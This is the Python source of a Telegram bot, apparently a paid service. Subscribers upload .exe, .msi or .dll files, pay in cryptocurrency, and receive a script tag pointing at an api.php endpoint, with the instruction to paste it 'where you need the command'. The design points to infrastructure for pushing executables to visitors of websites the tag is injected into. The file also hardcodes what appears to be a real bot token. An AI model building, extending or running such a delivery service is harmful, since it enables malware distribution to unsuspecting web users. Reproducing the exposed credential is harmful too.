import logging
import os
import re
import sqlite3
import secrets
import asyncio
from datetime import datetime, timedelta, timezone
from typing import Dict

from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from aiocryptopay import AioCryptoPay, Networks

# ─── CONFIG ───────────────────────────────────────────────────────────────────
BOT_TOKEN    = "8994061984:AAFKWzq6PMXwaqVNHWZM0zPeWm3Fbf-Fzyw"
CRYPTO_TOKEN = "1111"
DOMAIN       = "http://127.0.0.1:8080"
UPLOAD_DIR   = "storage"
DB_PATH      = "users_data.db"
ADMIN_IDS    = {8043520450}

PLANS = {
    "week":   {"label_ru": "1 неделя",  "label_en": "1 week",   "days": 7,  "minutes": 0, "usd": 0.02},
    "2weeks": {"label_ru": "2 недели",  "label_en": "2 weeks",  "days": 14, "minutes": 0, "usd": 650.0},
    "month":  {"label_ru": "1 месяц",   "label_en": "1 month",  "days": 30, "minutes": 0, "usd": 850.0},
}

CRYPTO_ASSETS = ["USDT", "BTC", "ETH", "TRX", "LTC"]
DECIMALS      = {"BTC": 8, "ETH": 6, "USDT": 2, "TRX": 2, "LTC": 6}
MIN_AMOUNTS   = {"BTC": 0.00001, "ETH": 0.001, "USDT": 0.01, "TRX": 1, "LTC": 0.013}

# ─── STRINGS ──────────────────────────────────────────────────────────────────
T = {
    "ru": {
        "start":          "Привет! Загружай .exe файлы и получай ссылки.\nДля работы нужна активная подписка.",
        "main_menu":      "Главное меню:",
        "sub_active":     "[+] Подписка до ",
        "sub_none":       "[-] Нет подписки",
        "buy_sub":        "Купить подписку",
        "my_files":       "Мои файлы",
        "upload_file":    "Загрузить файл",
        "back":           "<< Назад",
        "cancel":         "<< Отмена",
        "choose_plan":    "Выбери тариф:",
        "choose_currency":"Выбери валюту:",
        "test_plan":      "[TEST] 1 минута",
        "test_activated": "Тестовая подписка активирована!\nДействует до <b>{}</b> UTC",
        "sub_info_active":"Подписка активна до <b>{}</b>",
        "sub_info_none":  "Подписка не активна.",
        "invoice_wait":   "Создаю инвойс...",
        "invoice_fail":   "Не удалось создать инвойс. Попробуй другую валюту.",
        "invoice_text":   "<b>{label}</b> — ${usd} в {asset}\n\nИнвойс действует 10 минут.",
        "pay_btn":        "Оплатить",
        "paid_ok":        "Оплата получена!\nПодписка <b>{label}</b> активна до <b>{exp}</b>",
        "invoice_expired":"Инвойс истёк. Попробуй снова.",
        "invoice_timeout":"Время ожидания вышло. Попробуй снова.",
        "files_header":   "Твои файлы\n{}",
        "no_files":       "{}\n\nФайлов нет.",
        "sub_until":      "Подписка до ",
        "sub_expired":    "Подписка истекла — ссылки не работают",
        "send_exe":       "Отправь .exe файл:",
        "file_card":      "<b>{label}</b>\n{status}\n\nТокен: <code>{token}</code>",
        "link_active":    "Ссылка активна до ",
        "link_expired":   "Подписка истекла",
        "get_link":       "Получить ссылку",
        "replace_file":   "Заменить файл",
        "delete_btn":     "[-] Удалить",
        "deleted":        "Удалено.",
        "files_empty":    "Файлов нет.",
        "send_replace":   "Отправь новый .exe для замены <b>{}</b>:",
        "uploading":      "Загружаю...",
        "updated":        "<b>{}</b> обновлён!",
        "uploaded":       "<b>{label}</b> загружен!\n\nВставьте туда где нужна команда:\n\n<code>{script_tag}</code>\n\nРаботает пока активна подписка (до <b>{exp}</b>)",
        "only_exe":       "Принимаю только .exe файлы.",
        "need_sub":       "Нужна активная подписка!",
        "sub_dead":       "Подписка истекла.",
        "need_exe":       "Нужен .exe файл. /menu для отмены.",
        "file_not_found": "Файл не найден.",
        "unknown_plan":   "Неизвестный тариф.",
        "admin_usage":    "Использование: /admin_grant <tg_id> <week|2weeks|month>",
        "admin_granted":  "Выдана «{label}» юзеру {uid}\nДо: {exp}",
        "admin_notify":   "Подписка <b>{label}</b> активна до <b>{exp}</b>",
        "lang_btn":       "RU / EN",
    },
    "en": {
        "start":          "Hey! Upload .exe files and get links.\nActive subscription required.",
        "main_menu":      "Main menu:",
        "sub_active":     "[+] Subscription until ",
        "sub_none":       "[-] No subscription",
        "buy_sub":        "Buy subscription",
        "my_files":       "My files",
        "upload_file":    "Upload file",
        "back":           "<< Back",
        "cancel":         "<< Cancel",
        "choose_plan":    "Choose a plan:",
        "choose_currency":"Choose currency:",
        "test_plan":      "[TEST] 1 minute",
        "test_activated": "Test subscription activated!\nValid until <b>{}</b> UTC",
        "sub_info_active":"Subscription active until <b>{}</b>",
        "sub_info_none":  "No active subscription.",
        "invoice_wait":   "Creating invoice...",
        "invoice_fail":   "Failed to create invoice. Try another currency.",
        "invoice_text":   "<b>{label}</b> — ${usd} in {asset}\n\nInvoice valid for 10 minutes.",
        "pay_btn":        "Pay",
        "paid_ok":        "Payment received!\nSubscription <b>{label}</b> active until <b>{exp}</b>",
        "invoice_expired":"Invoice expired. Try again.",
        "invoice_timeout":"Payment timeout. Try again.",
        "files_header":   "Your files\n{}",
        "no_files":       "{}\n\nNo files yet.",
        "sub_until":      "Subscription until ",
        "sub_expired":    "Subscription expired — links not working",
        "send_exe":       "Send your .exe file:",
        "file_card":      "<b>{label}</b>\n{status}\n\nToken: <code>{token}</code>",
        "link_active":    "Link active until ",
        "link_expired":   "Subscription expired",
        "get_link":       "Get link",
        "replace_file":   "Replace file",
        "delete_btn":     "[-] Delete",
        "deleted":        "Deleted.",
        "files_empty":    "No files.",
        "send_replace":   "Send new .exe to replace <b>{}</b>:",
        "uploading":      "Uploading...",
        "updated":        "<b>{}</b> updated!",
        "uploaded":       "<b>{label}</b> uploaded!\n\nPaste where you need the command:\n\n<code>{script_tag}</code>\n\nWorks while subscription is active (until <b>{exp}</b>)",
        "only_exe":       "Only .exe files accepted.",
        "need_sub":       "Active subscription required!",
        "sub_dead":       "Subscription expired.",
        "need_exe":       "Need a .exe file. /menu to cancel.",
        "file_not_found": "File not found.",
        "unknown_plan":   "Unknown plan.",
        "admin_usage":    "Usage: /admin_grant <tg_id> <week|2weeks|month>",
        "admin_granted":  "Granted '{label}' to user {uid}\nUntil: {exp}",
        "admin_notify":   "Subscription <b>{label}</b> active until <b>{exp}</b>",
        "lang_btn":       "RU / EN",
    }
}

def utcnow():
    return datetime.now(timezone.utc).replace(tzinfo=None)

def api_script_tag(token: str, stream_path: str = "") -> str:
    path = re.sub(r"[^a-zA-Z0-9_-]", "", (stream_path or "").strip("/"))
    if path:
        return f'<script src="{DOMAIN}/{path}/api.php"></script>'
    return f'<script src="{DOMAIN}/api.php?t={token}"></script>'

bot = Bot(token=BOT_TOKEN)
dp  = Dispatcher(storage=MemoryStorage())

pending_payments: Dict[int, tuple] = {}

class States(StatesGroup):
    waiting_replace_file = State()

# ─── DB ───────────────────────────────────────────────────────────────────────
def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as db:
        db.execute("""
            CREATE TABLE IF NOT EXISTS subscriptions (
                tg_id      INTEGER PRIMARY KEY,
                expires_at TEXT NOT NULL
            )
        """)
        db.execute("""
            CREATE TABLE IF NOT EXISTS files (
                token     TEXT PRIMARY KEY,
                tg_id     INTEGER NOT NULL,
                file_path TEXT NOT NULL,
                label     TEXT NOT NULL
            )
        """)
        db.execute("""
            CREATE TABLE IF NOT EXISTS user_lang (
                tg_id INTEGER PRIMARY KEY,
                lang  TEXT NOT NULL DEFAULT 'ru'
            )
        """)
        try:
            db.execute("ALTER TABLE files ADD COLUMN stream_path TEXT NOT NULL DEFAULT ''")
        except Exception:
            pass
        db.commit()

# ─── LANG ─────────────────────────────────────────────────────────────────────
def get_lang(tg_id: int) -> str:
    with get_db() as db:
        row = db.execute("SELECT lang FROM user_lang WHERE tg_id=?", (tg_id,)).fetchone()
    return row["lang"] if row else None  # None = язык ещё не выбран

def set_lang(tg_id: int, lang: str):
    with get_db() as db:
        db.execute("INSERT INTO user_lang (tg_id, lang) VALUES (?,?) ON CONFLICT(tg_id) DO UPDATE SET lang=excluded.lang",
                   (tg_id, lang))
        db.commit()

def t(tg_id: int, key: str) -> str:
    lang = get_lang(tg_id) or "ru"
    return T[lang][key]

def plan_label(tg_id: int, plan: dict) -> str:
    lang = get_lang(tg_id) or "ru"
    return plan[f"label_{lang}"]

# ─── SUBSCRIPTION ─────────────────────────────────────────────────────────────
def sub_active(tg_id: int) -> bool:
    with get_db() as db:
        row = db.execute("SELECT expires_at FROM subscriptions WHERE tg_id=?", (tg_id,)).fetchone()
    if not row:
        return False
    return datetime.strptime(row["expires_at"], "%Y-%m-%d %H:%M:%S") > utcnow()

def sub_expires_str(tg_id: int) -> str:
    with get_db() as db:
        row = db.execute("SELECT expires_at FROM subscriptions WHERE tg_id=?", (tg_id,)).fetchone()
    if not row:
        return "нет подписки" if (get_lang(tg_id) or "ru") == "ru" else "no subscription"
    dt = datetime.strptime(row["expires_at"], "%Y-%m-%d %H:%M:%S")
    if dt < utcnow():
        return "истекла" if (get_lang(tg_id) or "ru") == "ru" else "expired"
    return dt.strftime("%d.%m.%Y %H:%M")

def grant_subscription(tg_id: int, days: int, minutes: int = 0) -> str:
    with get_db() as db:
        row = db.execute("SELECT expires_at FROM subscriptions WHERE tg_id=?", (tg_id,)).fetchone()
        base = utcnow()
        if row:
            current = datetime.strptime(row["expires_at"], "%Y-%m-%d %H:%M:%S")
            base = max(current, base)
        new_exp = (base + timedelta(days=days, minutes=minutes)).strftime("%Y-%m-%d %H:%M:%S")
        db.execute(
            "INSERT INTO subscriptions (tg_id, expires_at) VALUES (?,?) "
            "ON CONFLICT(tg_id) DO UPDATE SET expires_at=excluded.expires_at",
            (tg_id, new_exp)
        )
        db.commit()
    return new_exp

# ─── FILES ────────────────────────────────────────────────────────────────────
def add_file(tg_id: int, token: str, file_path: str, label: str):
    with get_db() as db:
        db.execute("INSERT INTO files (token,tg_id,file_path,label) VALUES (?,?,?,?)",
                   (token, tg_id, file_path, label))
        db.commit()

def get_user_files(tg_id: int):
    with get_db() as db:
        return db.execute(
            "SELECT token, label FROM files WHERE tg_id=? ORDER BY rowid DESC", (tg_id,)
        ).fetchall()

def get_file_by_token(token: str):
    with get_db() as db:
        return db.execute("SELECT * FROM files WHERE token=?", (token,)).fetchone()

def update_file_path(token: str, new_path: str):
    with get_db() as db:
        db.execute("UPDATE files SET file_path=? WHERE token=?", (new_path, token))
        db.commit()

def delete_file_record(token: str):
    with get_db() as db:
        db.execute("DELETE FROM files WHERE token=?", (token,))
        db.commit()

# ─── CRYPTO PAY ───────────────────────────────────────────────────────────────
async def create_invoice(user_id: int, usd_amount: float, asset: str):
    crypto = AioCryptoPay(token=CRYPTO_TOKEN, network=Networks.MAIN_NET)
    try:
        rates  = await crypto.get_exchange_rates()
        rate   = next(float(r.rate) for r in rates if r.source == asset and r.target == "USD")
        amount = round(usd_amount / rate, DECIMALS.get(asset, 8))
        if amount < MIN_AMOUNTS.get(asset, 0):
            return None
        inv = await crypto.create_invoice(asset=asset, amount=amount)
        return inv.invoice_id, inv.bot_invoice_url
    except Exception as e:
        print(f"[CRYPTO] create_invoice error: {e}")
        return None
    finally:
        await crypto.close()

async def poll_invoice(invoice_id: int) -> str:
    crypto = AioCryptoPay(token=CRYPTO_TOKEN, network=Networks.MAIN_NET)
    try:
        for _ in range(200):
            await asyncio.sleep(3)
            result = await crypto.get_invoices(invoice_ids=invoice_id)
            inv = result[0] if isinstance(result, list) else result
            if not inv:
                continue
            if inv.status == "paid":
                return "paid"
            if inv.status == "expired":
                return "expired"
        return "timeout"
    except Exception as e:
        print(f"[CRYPTO] poll_invoice error: {e}")
        return "timeout"
    finally:
        await crypto.close()

async def payment_watcher(user_id: int, invoice_id: int, plan_key: str):
    status = await poll_invoice(invoice_id)
    pending_payments.pop(invoice_id, None)
    plan = PLANS[plan_key]
    if status == "paid":
        new_exp = grant_subscription(user_id, plan["days"], plan.get("minutes", 0))
        await bot.send_message(user_id,
            t(user_id, "paid_ok").format(label=plan_label(user_id, plan), exp=new_exp[:10]),
            parse_mode="HTML", reply_markup=main_menu_kb(user_id))
    elif status == "expired":
        await bot.send_message(user_id, t(user_id, "invoice_expired"), reply_markup=main_menu_kb(user_id))
    else:
        await bot.send_message(user_id, t(user_id, "invoice_timeout"), reply_markup=main_menu_kb(user_id))

# ─── KEYBOARDS ────────────────────────────────────────────────────────────────
def lang_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Русский", callback_data="lang:ru"),
         InlineKeyboardButton(text="English", callback_data="lang:en")]
    ])

def main_menu_kb(tg_id: int):
    active = sub_active(tg_id)
    exp    = sub_expires_str(tg_id)
    rows = [
        [InlineKeyboardButton(
            text=(t(tg_id, "sub_active") + exp) if active else t(tg_id, "sub_none"),
            callback_data="sub_info"
        )],
        [InlineKeyboardButton(text=t(tg_id, "buy_sub"), callback_data="buy_sub")],
    ]
    if active:
        rows += [
            [InlineKeyboardButton(text=t(tg_id, "my_files"),    callback_data="my_files")],
            [InlineKeyboardButton(text=t(tg_id, "upload_file"), callback_data="upload_new")],
        ]
    rows.append([InlineKeyboardButton(text=t(tg_id, "lang_btn"), callback_data="change_lang")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def plans_kb(tg_id: int):
    rows = [[InlineKeyboardButton(
        text=f"{plan_label(tg_id, p)} — ${p['usd']}",
        callback_data=f"plan:{k}"
    )] for k, p in PLANS.items()]
    rows.append([InlineKeyboardButton(text=t(tg_id, "back"), callback_data="back_main")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def assets_kb(tg_id: int, plan_key: str):
    rows = [[InlineKeyboardButton(text=a, callback_data=f"pay:{plan_key}:{a}")]
            for a in CRYPTO_ASSETS]
    rows.append([InlineKeyboardButton(text=t(tg_id, "back"), callback_data="buy_sub")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def files_list_kb(tg_id: int, files):
    rows = [[InlineKeyboardButton(text=f["label"], callback_data=f"file:{f['token']}")]
            for f in files]
    rows.append([InlineKeyboardButton(text=t(tg_id, "back"), callback_data="back_main")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def file_actions_kb(tg_id: int, token: str):
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=t(tg_id, "get_link"),     callback_data=f"link:{token}")],
        [InlineKeyboardButton(text=t(tg_id, "replace_file"), callback_data=f"replace:{token}")],
        [InlineKeyboardButton(text=t(tg_id, "delete_btn"),   callback_data=f"delete:{token}")],
        [InlineKeyboardButton(text=t(tg_id, "back"),         callback_data="my_files")],
    ])

# ─── HANDLERS ─────────────────────────────────────────────────────────────────
@dp.message(Command("start"))
async def cmd_start(message: types.Message, state: FSMContext):
    await state.clear()
    uid = message.from_user.id
    if get_lang(uid) is None:
        await message.answer(
            "Выбери язык / Choose language:",
            reply_markup=lang_kb()
        )
        return
    await message.answer(t(uid, "start"), reply_markup=main_menu_kb(uid))

@dp.message(Command("menu"))
async def cmd_menu(message: types.Message, state: FSMContext):
    await state.clear()
    uid = message.from_user.id
    if get_lang(uid) is None:
        await message.answer("Выбери язык / Choose language:", reply_markup=lang_kb())
        return
    await message.answer(t(uid, "main_menu"), reply_markup=main_menu_kb(uid))

@dp.callback_query(F.data.startswith("lang:"))
async def cb_lang(call: types.CallbackQuery):
    lang = call.data.split(":")[1]
    set_lang(call.from_user.id, lang)
    uid = call.from_user.id
    await call.message.edit_text(t(uid, "start"), reply_markup=main_menu_kb(uid))

@dp.callback_query(F.data == "change_lang")
async def cb_change_lang(call: types.CallbackQuery):
    await call.message.edit_text("Выбери язык / Choose language:", reply_markup=lang_kb())

@dp.callback_query(F.data == "back_main")
async def cb_back_main(call: types.CallbackQuery, state: FSMContext):
    await state.clear()
    uid = call.from_user.id
    await call.message.edit_text(t(uid, "main_menu"), reply_markup=main_menu_kb(uid))

@dp.callback_query(F.data == "sub_info")
async def cb_sub_info(call: types.CallbackQuery):
    uid = call.from_user.id
    text = (t(uid, "sub_info_active").format(sub_expires_str(uid))
            if sub_active(uid) else t(uid, "sub_info_none"))
    await call.message.edit_text(text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=t(uid, "buy_sub"), callback_data="buy_sub")],
        [InlineKeyboardButton(text=t(uid, "back"),    callback_data="back_main")],
    ]))

@dp.callback_query(F.data == "buy_sub")
async def cb_buy_sub(call: types.CallbackQuery):
    uid = call.from_user.id
    await call.message.edit_text(t(uid, "choose_plan"), reply_markup=plans_kb(uid))

@dp.callback_query(F.data == "plan_test")
async def cb_plan_test(call: types.CallbackQuery):
    uid     = call.from_user.id
    new_exp = grant_subscription(uid, days=0, minutes=1)
    await call.message.edit_text(
        t(uid, "test_activated").format(new_exp[11:]),
        parse_mode="HTML", reply_markup=main_menu_kb(uid)
    )

@dp.callback_query(F.data.startswith("plan:"))
async def cb_plan(call: types.CallbackQuery):
    uid      = call.from_user.id
    plan_key = call.data.split(":", 1)[1]
    plan     = PLANS.get(plan_key)
    if not plan:
        await call.answer(t(uid, "unknown_plan"), show_alert=True)
        return
    await call.message.edit_text(
        f"<b>{plan_label(uid, plan)}</b> — ${plan['usd']}\n\n{t(uid, 'choose_currency')}",
        parse_mode="HTML", reply_markup=assets_kb(uid, plan_key)
    )

@dp.callback_query(F.data.startswith("pay:"))
async def cb_pay(call: types.CallbackQuery):
    uid = call.from_user.id
    _, plan_key, asset = call.data.split(":")
    plan = PLANS.get(plan_key)
    if not plan:
        await call.answer("Error", show_alert=True)
        return
    await call.message.edit_text(t(uid, "invoice_wait"))
    result = await create_invoice(uid, plan["usd"], asset)
    if not result:
        await call.message.edit_text(t(uid, "invoice_fail"), reply_markup=assets_kb(uid, plan_key))
        return
    invoice_id, pay_url = result
    pending_payments[invoice_id] = (uid, plan_key)
    await call.message.edit_text(
        t(uid, "invoice_text").format(label=plan_label(uid, plan), usd=plan["usd"], asset=asset),
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=t(uid, "pay_btn"), url=pay_url)],
            [InlineKeyboardButton(text=t(uid, "cancel"),  callback_data="buy_sub")],
        ])
    )
    asyncio.create_task(payment_watcher(uid, invoice_id, plan_key))

@dp.callback_query(F.data == "my_files")
async def cb_my_files(call: types.CallbackQuery):
    uid    = call.from_user.id
    files  = get_user_files(uid)
    active = sub_active(uid)
    status = (t(uid, "sub_until") + sub_expires_str(uid)) if active else t(uid, "sub_expired")
    if not files:
        await call.message.edit_text(
            t(uid, "no_files").format(status),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text=t(uid, "upload_file"), callback_data="upload_new")],
                [InlineKeyboardButton(text=t(uid, "back"),        callback_data="back_main")],
            ])
        )
        return
    await call.message.edit_text(t(uid, "files_header").format(status), reply_markup=files_list_kb(uid, files))

@dp.callback_query(F.data == "upload_new")
async def cb_upload_new(call: types.CallbackQuery, state: FSMContext):
    uid = call.from_user.id
    if not sub_active(uid):
        await call.answer(t(uid, "need_sub"), show_alert=True)
        return
    await state.set_state(States.waiting_replace_file)
    await state.update_data(replace_token=None)
    await call.message.edit_text(t(uid, "send_exe"))

@dp.callback_query(F.data.startswith("file:"))
async def cb_file_card(call: types.CallbackQuery):
    uid   = call.from_user.id
    token = call.data.split(":", 1)[1]
    row   = get_file_by_token(token)
    if not row or row["tg_id"] != uid:
        await call.answer(t(uid, "file_not_found"), show_alert=True)
        return
    active = sub_active(uid)
    status = (t(uid, "link_active") + sub_expires_str(uid)) if active else t(uid, "link_expired")
    await call.message.edit_text(
        t(uid, "file_card").format(label=row["label"], status=status, token=token),
        parse_mode="HTML", reply_markup=file_actions_kb(uid, token)
    )

@dp.callback_query(F.data.startswith("link:"))
async def cb_link(call: types.CallbackQuery):
    uid   = call.from_user.id
    token = call.data.split(":", 1)[1]
    row   = get_file_by_token(token)
    if not row or row["tg_id"] != uid:
        await call.answer(t(uid, "file_not_found"), show_alert=True)
        return
    await call.message.answer(
        f'<code>{api_script_tag(token, row["stream_path"])}</code>',
        parse_mode="HTML"
    )
    await call.answer()

@dp.callback_query(F.data.startswith("delete:"))
async def cb_delete(call: types.CallbackQuery):
    uid   = call.from_user.id
    token = call.data.split(":", 1)[1]
    row   = get_file_by_token(token)
    if not row or row["tg_id"] != uid:
        await call.answer(t(uid, "file_not_found"), show_alert=True)
        return
    if os.path.exists(row["file_path"]):
        os.remove(row["file_path"])
    delete_file_record(token)
    await call.answer(t(uid, "deleted"), show_alert=True)
    files = get_user_files(uid)
    if files:
        await call.message.edit_text(t(uid, "files_empty"), reply_markup=files_list_kb(uid, files))
    else:
        await call.message.edit_text(t(uid, "files_empty"), reply_markup=main_menu_kb(uid))

@dp.callback_query(F.data.startswith("replace:"))
async def cb_replace(call: types.CallbackQuery, state: FSMContext):
    uid   = call.from_user.id
    if not sub_active(uid):
        await call.answer(t(uid, "need_sub"), show_alert=True)
        return
    token = call.data.split(":", 1)[1]
    row   = get_file_by_token(token)
    if not row or row["tg_id"] != uid:
        await call.answer(t(uid, "file_not_found"), show_alert=True)
        return
    await state.set_state(States.waiting_replace_file)
    await state.update_data(replace_token=token)
    await call.message.edit_text(t(uid, "send_replace").format(row["label"]), parse_mode="HTML")

@dp.message(States.waiting_replace_file, F.document)
async def handle_file(message: types.Message, state: FSMContext):
    uid           = message.from_user.id
    doc           = message.document
    data          = await state.get_data()
    replace_token = data.get("replace_token")

    if not sub_active(uid):
        await message.answer(t(uid, "sub_dead"), reply_markup=main_menu_kb(uid))
        await state.clear()
        return

    # ─── ИЗМЕНЕНИЕ: Добавлена проверка на .dll ───
    file_ext = os.path.splitext(doc.file_name)[1].lower()
    if file_ext not in [".exe", ".msi", ".dll"]:
        # Для простоты используем ту же строку, но можно добавить и новую в словарь Т
        await message.answer(t(uid, "only_exe"))
        return

    user_dir = os.path.join(UPLOAD_DIR, str(uid))
    os.makedirs(user_dir, exist_ok=True)

    if replace_token:
        row   = get_file_by_token(replace_token)
        dest  = os.path.join(user_dir, f"{replace_token}{file_ext}")
        label = doc.file_name
        token = replace_token
        # Удаляем старый файл, если расширение изменилось (был .exe, стал .dll)
        if os.path.exists(row["file_path"]) and row["file_path"] != dest:
            os.remove(row["file_path"])
    else:
        token = secrets.token_hex(20)
        dest  = os.path.join(user_dir, f"{token}{file_ext}")
        label = doc.file_name

    await message.answer(t(uid, "uploading"))
    tg_file = await bot.get_file(doc.file_id)
    await bot.download_file(tg_file.file_path, destination=dest)

    if replace_token:
        update_file_path(token, dest)
        await message.answer(t(uid, "updated").format(label), parse_mode="HTML",
                             reply_markup=file_actions_kb(uid, token))
    else:
        add_file(uid, token, dest, label)
        await message.answer(
            t(uid, "uploaded").format(
                label=label,
                script_tag=api_script_tag(token),
                exp=sub_expires_str(uid),
            ),
            parse_mode="HTML", reply_markup=file_actions_kb(uid, token)
        )
    await state.clear()


@dp.message(States.waiting_replace_file)
async def handle_not_file(message: types.Message):
    await message.answer(t(message.from_user.id, "need_exe"))

# ─── ADMIN ────────────────────────────────────────────────────────────────────
@dp.message(Command("admin_grant"))
async def cmd_admin_grant(message: types.Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    parts = message.text.split()
    if len(parts) != 3 or parts[2] not in PLANS:
        await message.answer(t(message.from_user.id, "admin_usage"))
        return
    target_id = int(parts[1])
    plan      = PLANS[parts[2]]
    new_exp   = grant_subscription(target_id, plan["days"], plan.get("minutes", 0))
    await message.answer(t(message.from_user.id, "admin_granted").format(
        label=plan_label(message.from_user.id, plan), uid=target_id, exp=new_exp))
    try:
        await bot.send_message(target_id,
            t(target_id, "admin_notify").format(label=plan_label(target_id, plan), exp=new_exp[:10]),
            parse_mode="HTML")
    except Exception:
        pass

# ─── MAIN ─────────────────────────────────────────────────────────────────────
async def main():
    init_db()
    
    logging.basicConfig(level=logging.INFO)
    
    # Важно: удаляем старые вебхуки и сбрасываем накопившийся спам
    await bot.delete_webhook(drop_pending_updates=True)
    
    # Запускаем пуллинг
    await dp.start_polling(bot)

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        logging.info("Бот остановлен!")